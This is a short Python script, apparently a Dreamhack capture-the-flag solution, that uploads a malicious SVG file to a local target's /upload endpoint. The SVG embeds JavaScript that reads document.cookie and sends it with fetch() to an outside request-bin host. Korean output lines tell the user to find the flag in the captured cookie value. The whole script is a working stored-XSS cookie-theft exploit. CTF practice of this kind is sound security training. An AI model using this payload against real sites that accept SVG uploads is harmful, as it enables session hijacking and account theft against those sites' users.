import requests

TARGET = "http://localhost:8080"
BIN = "https://qbbjqag.request.dreamhack.games"

js = f'fetch("{BIN}/?c=" + encodeURIComponent(document.cookie))'

svg = (
    '<svg xmlns="http://www.w3.org/2000/svg">' + '<script>' + js + '</script>' + '</svg>'
)

print("[+] SVG:", svg)

files ={"file": ("x.svg", svg, "image/svg+xml")}
res = requests.post(TARGET + "/upload", files=files)

print("[+] 상태:", res.status_code)
print("[+] 이동한 주소:", res.url)
print("[+] 이제 Request Bin을 새로고침해서 c= 값의 DH{ 를 찾으세요")